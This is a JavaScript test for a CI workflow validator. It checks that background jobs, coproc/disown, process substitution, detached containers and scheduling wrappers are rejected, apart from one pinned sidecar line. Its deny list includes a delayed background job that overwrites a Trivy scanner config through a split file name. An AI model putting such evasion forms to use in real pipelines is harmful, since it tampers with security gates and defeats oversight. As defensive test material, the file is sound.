test('Task 002-28 round 2: no background job control or coproc/disown in any run step except the one pinned gate 5 sidecar start', () => {
  assert.deepEqual(backgroundProblems(wf), []);
  const bgLine = text.split('\n').filter((l) => l.trim().endsWith('2>&1 &'));
  assert.equal(bgLine.length, 1, 'exactly one background line in ci.yml: the gate 5 sidecar start');
  const VENV_LAST = '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n      - name: Base-image digest';
  const inVenv = (line) => mutate(text, VENV_LAST, VENV_LAST.replace('-e .\n', `-e .\n          ${line}\n`));
  const bad = [
    '( sleep 240; printf x > "tri""vy.yaml" ) &',
    'sleep 240 &',
    'sleep 240&',
    '{ sleep 240; touch x; } &',
    'sleep 1 & echo ok',
    'sleep 240 >/dev/null 2>&1 &',
    'cp a b &',
    '.venv/bin/python -m inguard.sidecar --host 127.0.0.1 --port 9 > "$RUNNER_TEMP/sidecar.log" 2>&1 &',
    'coproc sleep 240',
    'sleep 240 & disown',
    'disown -a',
    'x=$(sleep 1 &)',
    'echo "$(sleep 240 &)"',
    ': < <(sleep 240; touch x)',
    'true > >(sleep 240; touch x)',
    'docker run -d --rm busybox:1.36 sleep 240',
    'docker run -itd busybox:1.36 sleep 240',
    'docker start x',
  ];
  for (const line of bad) assert.match(gateProblems(inVenv(line)).join('\n'), /background job control|coproc \/ disown|process substitution|detached container/, line);
  for (const line of ['systemd-run --user sleep 240', 'echo x | at now', 'echo x | batch']) assert.match(gateProblems(inVenv(line)).join('\n'), /command wrapper/, line);
  // the pinned line is allowed only in the parity job: copied into another job it fails
  const SIDE = '          .venv/bin/python -m inguard.sidecar --host 127.0.0.1 --port "$INGUARD_SIDECAR_PORT" \\\n            > "$RUNNER_TEMP/sidecar.log" 2>&1 &\n';
  assert.ok(text.includes(SIDE));
  assert.match(gateProblems(inVenv(SIDE.trim().replace(/\\\n\s*/, ''))).join('\n'), /background job control/);
  // the same line with another port argument is not the pinned line
  assert.match(gateProblems(mutate(text, '--port "$INGUARD_SIDECAR_PORT" \\\n', '--port 9999 \\\n')).join('\n'), /background job control/);
  // forms that are not background jobs stay accepted
  for (const ok of ['echo a && echo b', 'echo x >&2', 'echo y 2>&1', "echo 'a & b'", 'echo a \\& b', 'echo z |& cat', 'true || echo no']) assert.deepEqual(backgroundProblems(YAML.parse(inVenv(ok))), [], ok);
});
